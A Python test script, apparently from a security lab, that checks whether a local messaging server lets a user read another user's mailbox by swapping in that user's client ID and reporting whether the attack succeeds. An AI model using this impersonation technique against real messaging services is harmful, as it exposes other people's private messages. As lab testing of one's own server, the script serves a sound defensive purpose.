import sys, os
from messaging_client import MessagingClient, ServerError

# Checks if youve added --incsecure in the command line, i dont think i actually need this for this one as it targets a server vunerabliity
#INSECURE = "--insecure" in sys.argv
PORT = 8443

statefiles = {"aliceAttack.state", "bobAttack.state", "malloryAttack.state"}

# removing any leftover
for item in statefiles:
    if os.path.exists(item):
        os.remove(item)

try:
    # creating then adding the users and then conncecting them
    alice = MessagingClient("localhost", PORT, "aliceAttack.state", "alice")
    bob = MessagingClient("localhost", PORT, "bobAttack.state", "bob")
    malllory = MessagingClient("localhost", PORT, "malloryAttack.state", "mallory")
    alice.connect()
    bob.connect()
    malllory.connect()

    # send message to bob into his mailbox on the server
    alice.send_message(bob.client_id, "secret message!!")
    # save both ids
    Malloryid = malllory.client_id
    Bobid = bob.client_id
    # set mallories id to bobs id
    malllory.state["client_id"] = Bobid
    try:
        # get requet (but obviusoly mallories id is bobs id), so trying to get bobs mailbox using malorys id. Which is now bobs.
        reply = malllory._request("GET", "/receive")
        envelopes = reply["envelopes"]
        if len(envelopes) != 0:
            # server allowed the read and returned the messages for bobs id
            print("ATTACK SUCCEEDED")
    except ServerError as e:
        if e.status == 401:
            # unauthorised, as the signature did not match
            print("ATTACK FAILED")
        else:
            print("ERROR")

    # set mallories id back to her own
    malllory.state["client_id"] = Malloryid
    # call poll to beck that bob has nothing in his "mailbox", it should be empty if --insecure called
    x = bob.poll_once()
    print("bob receives",x)
except:
    print("Could not run")

# delete all statefiles used.
for item in statefiles:
    if os.path.exists(item):
        os.remove(item)